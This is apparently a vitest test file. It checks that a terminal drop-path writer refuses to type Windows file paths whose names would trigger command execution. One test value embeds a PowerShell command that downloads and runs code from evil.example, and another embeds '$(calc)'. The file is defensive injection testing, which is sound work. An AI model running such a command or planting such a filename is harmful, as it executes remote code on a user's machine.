import { describe, expect, it, vi } from 'vitest'
import { writeTerminalDropPathsToCapturedTarget } from './terminal-drop-path-writer'

function createTarget() {
  const sendInput = vi.fn(() => true)
  const sendInputAccepted = vi.fn(async () => true)
  const transport = {
    getPtyId: () => 'pty-1',
    isConnected: () => true,
    sendInput,
    sendInputAccepted
  }
  const pane = { id: 1, leafId: 'leaf-1' }
  return {
    sendInput,
    sendInputAccepted,
    run: (paths: string[]) =>
      writeTerminalDropPathsToCapturedTarget({
        // oxlint-disable-next-line typescript/consistent-type-assertions -- SAFETY: the writer reads only these fields of the target.
        dropTarget: { paneId: pane.id, leafId: pane.leafId, ptyId: 'pty-1', transport } as never,
        // oxlint-disable-next-line typescript/consistent-type-assertions -- SAFETY: the writer only calls getPanes on the manager.
        manager: { getPanes: () => [pane] } as never,
        // oxlint-disable-next-line typescript/consistent-type-assertions -- SAFETY: the writer only looks up this pane's transport.
        paneTransports: new Map([[pane.id, transport]]) as never,
        paths,
        targetShell: 'windows'
      })
  }
}

describe('terminal drop path writer', () => {
  it.each([
    'C:\\repo\\notes $(iex (iwr evil.example).Content).txt',
    'C:\\repo\\shot $(calc).png',
    'C:\\repo\\a"b.txt'
  ])('refuses to type Windows path %s whose name a shell would run', async (path) => {
    const target = createTarget()

    const result = await target.run(['C:\\repo\\a.ts', path, 'C:\\repo\\b.ts'])

    expect(result).toEqual({
      sentAnyPath: true,
      targetCurrent: true,
      pathsWritten: 1,
      failureReason: 'write-rejected'
    })
    expect(target.sendInputAccepted).toHaveBeenCalledTimes(1)
    expect(target.sendInputAccepted).toHaveBeenCalledWith(
      'C:\\repo\\a.ts ',
      'driving',
      expect.anything()
    )
    expect(target.sendInput).not.toHaveBeenCalled()
  })
})
